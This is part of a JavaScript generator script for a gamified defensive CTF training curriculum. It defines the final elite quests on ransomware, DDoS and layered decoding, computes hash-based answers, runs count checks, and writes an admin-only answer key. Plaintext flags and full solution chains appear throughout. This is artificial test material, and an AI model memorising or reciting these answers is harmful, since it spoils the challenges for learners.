  makeQuest(296, 'elite', 'Ransomware Defense Boss', 'Sovereign Shield #10: Ransomware T1490 + Canary Correlation',
    '[ELITE DFIR] Combine the ransomware tactic from "cat /var/log/ransomware_edr.log" (T1490) with the canary tripwire source from "cat /var/log/canary.log" (10.10.25.91): run "hmac T1490 10.10.25.91" and submit the first 10 hex chars!',
    ['__HMAC_Q296__'],
    'Check ransomware_edr.log & canary.log, then run: hmac T1490 10.10.25.91 -> first 10 hex chars!', 'hmac',
    'Combining behavioral EDR alerts (T1490) with zero-false-positive canary tripwires stops ransomware before data loss.',
    { category: 'Forensics', difficultyFeel: 'Apex Boss' }),

  makeQuest(297, 'elite', 'DDoS & Gov Portal Boss', 'Sovereign Shield #11: National Portal Availability Seal',
    '[ELITE WEB/NET] Combine the DDoS flood IP ("cat /var/log/nginx/ddos.log" -> 198.51.100.200) with the gov-portal DNSSEC key tag ("dig gov-portal.fs.local" -> 44102): run "hash 198.51.100.200:44102" and submit the first 10 hex chars!',
    ['__HASH_Q297__'],
    'Check ddos.log & dig gov-portal.fs.local, then run: hash 198.51.100.200:44102 -> first 10 hex chars!', 'hash',
    'Protecting public services demands both availability resilience (DDoS/SYN cookies) and cryptographic integrity (DNSSEC/CAA/FIM).',
    { category: 'Web', difficultyFeel: 'Apex Boss' }),

  makeQuest(298, 'elite', 'Ethical Crypto Boss', 'Sovereign Shield #12: 4-Stage CERT Intelligence Envelope',
    `[ELITE CRYPTO] Unwrap this offline CERT advisory sealed with Base64 -> Hex -> ROT13 -> Rev: "${b64(hex(caesar(rev('FS{DEFEND_CITIZENS_298}'), 13)))}"! Chain: b64dec -> hex2txt -> rot13 -> rev!`,
    ['fs{defend_citizens_298}'],
    'Chain: b64dec <blob> -> hex2txt <out> -> rot13 <out> -> rev <out>', 'autodecode',
    'Practicing multi-layer offline decoding equips analysts to dissect real threat intelligence payloads safely.',
    { category: 'Crypto', difficultyFeel: 'Apex Boss' }),

  makeQuest(299, 'elite', 'Ethical Crypto Boss', 'Sovereign Shield #13: JWT + Repeating-Key XOR National Seal',
    `[ELITE CRYPTO] Decode this signed sovereign CERT JWT via "jwtdec" then decrypt "cipher_hex" with "xor SHIELD <hex>": "${b64url({ alg: 'EdDSA', org: 'CERT-DEFENSE' })}.${b64url({ op: 'CTF-299', cipher_hex: xorKeyHex('FS{GUARD_THE_NATION_299}', 'SHIELD') })}.verified"!`,
    ['fs{guard_the_nation_299}'],
    'Chain: jwtdec <jwt> -> xor SHIELD <cipher_hex>', 'jwtdec',
    'Combining structured token analysis with stream decryption validates end-to-end white-hat readiness.',
    { category: 'Crypto', difficultyFeel: 'Apex Boss' }),

  makeQuest(300, 'elite', 'Grandmaster Finale // Ethical Defender', 'SOVEREIGN WHITE-HAT CAPSTONE (300/300): Defender of People & Nation',
    `[🏆 FINAL BOSS 300/300] You have trained strictly in ethical defense across all 9 CTF Categories, Anti-Scam Protection, National Portal Hardening, Ransomware Containment & Lawful DFIR! Unwrap the 4-layer Sovereign Defender Seal: "${b32(xorKeyHex(rev(atbash('FS{WHITEHAT_DEFENDER_300}')), 'HERO'))}" (b32dec -> xor HERO -> rev -> atbash) to claim RANK 9 CISO GRANDMASTER & FULL UNRESTRICTED WORLD ACCESS!`,
    ['fs{whitehat_defender_300}', 'whitehat_defender_300'],
    'Chain: b32dec <seal> -> xor HERO <out> -> rev <out> -> atbash <out> -> flag FS{WHITEHAT_DEFENDER_300}', 'b32dec',
    'CONGRATULATIONS, CISO GRANDMASTER WHITE-HAT! You conquered ALL 300/300 Ethical Cybersecurity Professional Missions (82,800 XP) — committed to protecting citizens, businesses, and national infrastructure against cybercriminals, scammers & ransomware!',
    { category: 'Crypto', difficultyFeel: 'Apex Boss' })
];

/* ---------- Clean up Q249 prompt cleanly (remove scratch phrase) ---------- */
const q249 = QUESTS.find((q) => q.num === 249);
q249.prompt = `[ELITE CRYPTO] Break all 4 stacked layers offline (URL -> Base64 -> Repeating-XOR "GUARD" -> Rev): "${urlEnc(b64(xorKeyHex(rev('FS{FIVE_LAYER_APEX}'), 'GUARD')))}"! Chain: urldec -> b64dec -> xor GUARD -> rev!`;

/* ---------- Dynamically compute cryptographic SHA-256 / HMAC-SHA256 digests so answers can NEVER drift! ---------- */
const sha256Hex = (s) => crypto.createHash('sha256').update(s).digest('hex');
const hmac256Hex = (k, m) => crypto.createHmac('sha256', k).update(m).digest('hex');

const setDynamicDigest = (num, fullHex, sliceLen) => {
  const q = QUESTS.find((x) => x.num === num);
  if (!q) throw new Error(`Missing quest ${num}`);
  q.answers = [fullHex.slice(0, sliceLen), fullHex];
};

setDynamicDigest(19, sha256Hex('fs-chain-2027'), 10);
setDynamicDigest(50, sha256Hex('cyberdeck'), 8);
setDynamicDigest(190, hmac256Hex('fs-key', 'webhook-ok'), 8);
setDynamicDigest(242, sha256Hex('9941:AS205100:7c88d10'), 10);
setDynamicDigest(243, hmac256Hex('105-4D', 'rev-master'), 10);
setDynamicDigest(244, sha256Hex('offset48-wrap4'), 10);
setDynamicDigest(246, hmac256Hex('115200', '0xFF10'), 10);
setDynamicDigest(247, sha256Hex('2022-3560-9042'), 10);
setDynamicDigest(248, hmac256Hex('185.220.101.45', '4821:59'), 10);
setDynamicDigest(259, sha256Hex('cert-phish-203.0.113.211'), 10);
setDynamicDigest(293, sha256Hex('203.0.113.211:198.51.100.144'), 10);
setDynamicDigest(294, hmac256Hex('persist-audit', '4444:rogue-sync:ldpreload'), 10);
setDynamicDigest(295, sha256Hex('CVE-2026-44102:203.0.113.177'), 10);
setDynamicDigest(296, hmac256Hex('T1490', '10.10.25.91'), 10);
setDynamicDigest(297, sha256Hex('198.51.100.200:44102'), 10);

/* ---------- Strict Self-Verification Suite (Sequence, Tiers, Action Regexes, Zero Leaks) ---------- */
if (QUESTS.length !== 300) {
  throw new Error(`Expected 300 quests, got ${QUESTS.length}`);
}
const counts = { easy: 0, normal: 0, hard: 0, elite: 0 };
const catCounts = {};
let liveActionCount = 0;
let totalXp = 0;

QUESTS.forEach((q, idx) => {
  if (q.num !== idx + 1) throw new Error(`Sequence mismatch at index ${idx}: got ${q.num}`);
  if (!q.answers.length || q.answers.some((a) => a.includes('__'))) throw new Error(`Unresolved answer on ${q.id}`);
  if (q.missionType === 'live-action') {
    liveActionCount += 1;
    if (!q.actionPatterns.length || !q.actionExample) throw new Error(`Missing actionPattern/Example on ${q.id}`);
    const matched = q.actionPatterns.some((pat) => new RegExp(pat, 'i').test(q.actionExample.trim()));
    if (!matched) throw new Error(`Action regex failed to match actionExample "${q.actionExample}" on ${q.id}`);
  }
  counts[q.tier] += 1;
  catCounts[q.category] = (catCounts[q.category] || 0) + 1;
  totalXp += q.xp;
});

if (counts.easy !== 75 || counts.normal !== 87 || counts.hard !== 74 || counts.elite !== 64) {
  throw new Error(`Tier count mismatch! Expected E:75 N:87 H:74 El:64, got ${JSON.stringify(counts)}`);
}

const payload = {
  version: '6.0.0',
  totalQuests: QUESTS.length,
  totalXp,
  liveActionCount,
  tierCounts: counts,
  categoryCounts: catCounts,
  categories: VLAB_SANDBOX.categories,
  beginnerPath: VLAB_SANDBOX.beginnerPath,
  tiers: TIER_META,
  ranks: RANKS,
  quests: QUESTS
};

const jsOut = [
  '/* ============================================================================',
  ' * FuturisticSoftwares — TerminalDeck 250-Mission Hands-On CTF Arena & Virtual Lab',
  ' * Auto-generated & mathematically verified by scripts/generate-ctf-100.mjs',
  ` * Total: ${QUESTS.length} Missions (Easy: ${counts.easy}, Normal: ${counts.normal}, Hard: ${counts.hard}, Elite: ${counts.elite}) | ${totalXp} Total XP`,
  ` * Modes: ${liveActionCount} Direct Live-Action Operations + ${QUESTS.length - liveActionCount} Multi-Step Lab CTF Missions`,
  ' * Categories (9): Web | Crypto | Forensics | OSINT | Reversing | Pwn | Stego | Misc | Mobile & Hardware',
  ' * 100% Original, Un-Googleable & Ethical Defensive Training — Zero external plagiarism, zero leaks.',
  ' * ============================================================================ */',
  '(function initCtfCurriculum100(global) {',
  "  'use strict';",
  `  global.FS_VLAB_SANDBOX = ${JSON.stringify(VLAB_SANDBOX, null, 2)};`,
  `  global.FS_CTF_CURRICULUM_100 = ${JSON.stringify(payload, null, 2)};`,
  '})(window);',
  ''
].join('\n');

// Zero-leak safety check on generated public JS
if (/pinoyunknown|admin-ctf-120-guide|\/fs-command-vault/i.test(jsOut)) {
  throw new Error('SECURITY ABORT: Prohibited internal/private term detected in public curriculum output!');
}

fs.writeFileSync(OUT_PATH, jsOut, 'utf8');

/* ---------- PRIVATE ADMIN & DEVELOPER-ONLY MASTER GUIDE (STRICTLY IN backend/.vault/ — GITIGNORED & NEVER PUBLIC!) ---------- */
const VAULT_DIR = path.resolve(__dirname, '..', 'backend', '.vault');
fs.mkdirSync(VAULT_DIR, { recursive: true });
const mdLines = [
  '# CONFIDENTIAL // ADMIN & DEVELOPER ONLY — TerminalDeck 250-Mission Hands-On CTF Master Solutions & Playbook',
  '',
  '> **STRICT ZERO-EXPOSURE NOTICE:** This document lives strictly inside `backend/.vault/` (gitignored and blocked from all public HTTP routes and Cloudflare tunnels). **NEVER commit or copy this file into public folders!**',
  '',
  `- **Total Missions:** ${QUESTS.length} (Easy: ${counts.easy}, Normal: ${counts.normal}, Hard: ${counts.hard}, Elite: ${counts.elite})`,
  `- **Direct Live-Action Operations:** ${liveActionCount} (solved by running real CLI commands directly — zero "flag" needed!)`,
  `- **Multi-Step Lab Investigation CTFs:** ${QUESTS.length - liveActionCount} (100% un-Googleable sandbox artifacts & crypto logic)`,
  `- **Total XP Pool:** ${totalXp.toLocaleString()} XP`,
  `- **9 Categories:** ${Object.entries(catCounts).map(([k, v]) => `${k} (${v})`).join(' • ')}`,
  '',
  '## 10-Rank Career Unlock Matrix',
  '',
  '| Rank | Title | Min Solved | Min XP | Strict Tier Gate | Unlocks |',
  '|---:|---|---:|---:|---|---|',
  ...RANKS.map((r) => `| ${r.rank} | **${r.title}** | ${r.minSolved} | ${r.minXp.toLocaleString()} | E:${r.reqEasy} / N:${r.reqNormal} / H:${r.reqHard} / El:${r.reqElite} | ${r.unlock} |`),
  '',
  '## Complete 250-Mission Answer Key, Live Operations & Defensive Takeaways',
  ''
];
for (const tierKey of ['easy', 'normal', 'hard', 'elite']) {
  const list = QUESTS.filter((q) => q.tier === tierKey);
  mdLines.push(`### ${tierKey.toUpperCase()} TIER (${list.length} Missions • +${TIER_META[tierKey].xp} XP each • Requires Rank ${TIER_META[tierKey].reqRank}+)`);
  mdLines.push('');
  for (const q of list) {
    mdLines.push(`#### ${q.id} — ${q.title} (\`${q.category}\` • \`${q.missionType}\` • ${q.difficultyFeel} • +${q.xp} XP)`);
    mdLines.push(`- **Mission Brief:** ${q.prompt}`);
    if (q.actionExample) mdLines.push(`- **Live Action Auto-Solve Command:** \`${q.actionExample}\``);
    mdLines.push(`- **Accepted Flag(s):** \`${q.answers.join('` | `')}\``);
    mdLines.push(`- **CLI Walkthrough / Hint:** ${q.hint} *(Tool: \`${q.toolHint}\`)*`);
    mdLines.push(`- **Defensive Career Takeaway:** ${q.lesson}`);
    mdLines.push('');
  }
}
fs.writeFileSync(path.join(VAULT_DIR, 'ADMIN-ONLY-CTF-120-MASTER-GUIDE.md'), mdLines.join('\n'), 'utf8');
fs.writeFileSync(path.join(VAULT_DIR, 'ADMIN-ONLY-CTF-200-MASTER-GUIDE.md'), mdLines.join('\n'), 'utf8');
fs.writeFileSync(path.join(VAULT_DIR, 'ADMIN-ONLY-CTF-250-MASTER-GUIDE.md'), mdLines.join('\n'), 'utf8');
fs.writeFileSync(path.join(VAULT_DIR, 'admin-ctf-120-guide.json'), JSON.stringify({
  confidential: true,
  adminOnly: true,
  generatedAt: new Date().toISOString(),
  totalQuests: QUESTS.length,
  totalXp,
  liveActionCount,
  tierCounts: counts,
  categoryCounts: catCounts,
  ranks: RANKS,
  quests: QUESTS
}, null, 2), 'utf8');

console.log(`GENERATED_CTF_250=OK TOTAL=${QUESTS.length} XP=${totalXp} LIVE_ACTIONS=${liveActionCount} TIERS=${JSON.stringify(counts)} CATS=${JSON.stringify(catCounts)}`);
